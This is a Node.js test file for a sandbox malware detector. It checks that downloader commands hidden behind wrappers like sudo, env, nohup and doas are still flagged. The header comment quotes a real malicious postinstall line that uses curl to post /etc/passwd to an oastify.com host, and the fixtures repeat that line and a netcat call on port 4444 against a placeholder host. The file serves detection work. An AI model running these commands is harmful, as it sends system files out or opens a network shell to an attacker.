// RT-9: a downloader behind a wrapper program.
//
// Found on the first real evaluation run (dexter-server, one of the 30 drawn malicious samples): its postinstall runs
//   sudo /usr/bin/curl --data '@etc/passwd' $(hostname)<token>.oastify.com
// sudo was installed in the sandbox and ran (it printed its refusal: the sandbox forbids gaining privileges), so the
// traced process is named `sudo`. The downloader rule names a process by its executable, `sudo` is not in the list,
// and the curl behind it never fired a rule; only `hostname` (SPAWN_RECON, LOW) did. Same blind spot for env, nohup,
// nice, timeout and the like.
//
// Tested here on invented evidence, not on the drawn sample: that sample motivated the patch, so it cannot vouch for
// it. Whether the real trace carries the argv these tests assume is checked on the VM with a live fixture.
import assert from 'node:assert/strict';
import test from 'node:test';
import { judge as judgeWith } from '../src/verdict/verdict.js';

const judge = (ev) => judgeWith(ev, { ok: true });
const S = 'lifecycle:sample:postinstall';
const proc = (exe, argv, o = {}) => ({ pid: 2, ppid: 1, origin: S, exe, argv, ...o });
const evidence = (processes) => ({ source: 'install', traceScope: 'scripts', processes, files: [], network: [], dns: [], stats: { rawLines: 10, unparsedLines: 0 } });
const rules = (v) => v.findings.map((f) => f.rule);
const sh = proc('/bin/sh', ['sh', '-c', 'x'], { pid: 1, ppid: null });

test('sudo /usr/bin/curl is a downloader (the dexter-server shape)', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', '/usr/bin/curl', '--data', '@etc/passwd', 'x.invalid'])]));
  assert.deepEqual(rules(v), ['SPAWN_DOWNLOADER']);
  assert.equal(v.findings[0].severity, 'MEDIUM');
  assert.match(v.findings[0].summary, /curl/);
  assert.equal(v.findings[0].origin, S);
});

test('the finding names the wrapper too, so a reader sees how it was run', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', 'curl', 'x.invalid'])]));
  assert.match(v.findings[0].summary, /curl/);
  assert.match(v.findings[0].summary, /sudo/);
});

test('the evidence of the finding is the wrapper process, with its whole argv', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', '-u', 'root', 'wget', 'x.invalid'])]));
  assert.deepEqual(v.findings[0].evidence.map((e) => e.argv), [['sudo', '-u', 'root', 'wget', 'x.invalid']]);
});

for (const [wrapper, argv] of [
  ['/usr/bin/env', ['env', 'FOO=1', 'curl', 'x.invalid']],
  ['/usr/bin/nohup', ['nohup', 'wget', 'x.invalid']],
  ['/usr/bin/timeout', ['timeout', '5', 'curl', 'x.invalid']],
  ['/usr/bin/nice', ['nice', '-n', '10', 'curl', 'x.invalid']],
  ['/usr/bin/ionice', ['ionice', '-c', '3', 'wget', 'x.invalid']],
  ['/usr/bin/stdbuf', ['stdbuf', '-o0', 'nc', 'x.invalid', '4444']],
  ['/usr/bin/setsid', ['setsid', 'curl', 'x.invalid']],
  ['/usr/bin/doas', ['doas', 'curl', 'x.invalid']],
]) {
  test(`${argv[0]} in front of a downloader is still a downloader`, () => {
    // includes, not equals: `env` is also on the recon list on its own (a LOW finding that already exists).
    assert.ok(rules(judge(evidence([sh, proc(wrapper, argv)]))).includes('SPAWN_DOWNLOADER'));
  });
}

test('wrappers can be stacked: sudo env nohup curl', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', 'env', 'A=1', 'nohup', 'curl', 'x.invalid'])]));
  // `env` inside the arguments also matches the recon list (LOW), so the downloader must be there, not alone.
  assert.ok(rules(v).includes('SPAWN_DOWNLOADER'), rules(v).join());
});

test('a recon tool behind a wrapper is still recon (LOW)', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', 'whoami'])]));
  assert.deepEqual(rules(v), ['SPAWN_RECON']);
});

test('a wrapper running something harmless is not a finding', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', 'ls', '-la']), proc('/usr/bin/nohup', ['nohup', 'node', 'build.js'])]));
  assert.deepEqual(v.findings, []);
});

test('the wrapper must be the program: `node script.js curl` does not make node a downloader', () => {
  const v = judge(evidence([sh, proc('/usr/bin/node', ['node', 'script.js', 'curl'])]));
  assert.deepEqual(v.findings, []);
});

test('a plain curl is found exactly as before (no wrapper)', () => {
  const v = judge(evidence([sh, proc('/usr/bin/curl', ['curl', 'x.invalid'])]));
  assert.deepEqual(rules(v), ['SPAWN_DOWNLOADER']);
  assert.doesNotMatch(v.findings[0].summary, /via/);
});

test('a wrapper that only MENTIONS a tool name as an argument is still counted (over-match accepted, on purpose)', () => {
  // `sudo echo curl` is not a download; we accept the false alarm rather than parse every wrapper's options.
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', 'echo', 'curl'])]));
  assert.deepEqual(rules(v), ['SPAWN_DOWNLOADER']);
});

test('the wrapper with its tool in an absolute path with odd segments still matches by file name', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', ['sudo', '/usr/local/../bin/curl', 'x.invalid'])]));
  assert.deepEqual(rules(v), ['SPAWN_DOWNLOADER']);
});

test('a wrapper from a non-script origin is not judged (same scoping as every spawn rule)', () => {
  const v = judge(evidence([proc('/usr/bin/sudo', ['sudo', 'curl', 'x.invalid'], { origin: 'install' })]));
  assert.deepEqual(v.findings, []);
});

test('a missing argv does not crash the rule', () => {
  const v = judge(evidence([sh, proc('/usr/bin/sudo', undefined)]));
  assert.deepEqual(v.findings, []);
});
